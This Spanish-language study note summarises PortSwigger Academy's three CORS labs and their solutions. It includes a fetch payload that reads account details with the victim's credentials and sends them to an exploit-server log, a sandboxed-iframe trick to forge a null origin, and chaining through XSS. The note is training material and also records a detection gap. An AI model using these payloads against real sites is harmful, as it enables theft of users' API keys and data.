---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/cors"
formato: curso
leido: 
aliases:
  - PortSwigger CORS
tags:
  - dominio/web
---

# @portswigger-cors-labs

## De qué va

Academy de PortSwigger, módulo **Cross-origin resource sharing (CORS)**. Tres labs: reflejo del origen, origen `null` confiado, y protocolo inseguro confiado. Ejes en [[MOC - CORS]].

## Progresión del módulo

Reflejo del origen con credenciales → confianza en `Origin: null` → confianza en subdominio HTTP (encadena XSS).

## Labs

### CORS vulnerability with basic origin reflection

> [!example]- Solución
> **Aísla:** reflejo del origen → [[CORS - reflejo del origen con credenciales]]
> `/accountDetails` refleja cualquier `Origin` con `Access-Control-Allow-Credentials: true`. Script en el exploit server:
> `fetch('https://TARGET/accountDetails',{credentials:'include'}).then(r=>r.text()).then(t=>location='/log?key='+t)`. Entregar a la víctima → roba la API key.

^reflejo-origen

### CORS vulnerability with trusted null origin

> [!example]- Solución
> **Aísla:** `Origin: null` confiado → [[CORS - reflejo del origen con credenciales]]
> Solo confía en `null`. Generarlo desde un iframe sandbox: `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>…fetch…</script>">`. El sandbox fuerza `Origin: null`.

^null-origin

### CORS vulnerability with trusted insecure protocols

> [!example]- Solución
> **Aísla:** subdominio HTTP confiado → [[CORS - reflejo del origen con credenciales]] + [[XSS - reflejado]]
> Confía en cualquier subdominio, incluido HTTP. Hallar un XSS reflejado en un subdominio `http://stock.TARGET` e inyectar ahí el script de robo CORS, que sí es un origen confiable.

^protocolo-inseguro

## Qué me llevo

- [ ] Validar → [[CORS - reflejo del origen con credenciales]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Hueco de detección (`Origin` no registrado por defecto) ya documentado en [[MOC - CORS]]

## Notas

Alta confianza en los tres. El hueco azul estructural (el `Origin` no se loguea) está anotado en el MOC.
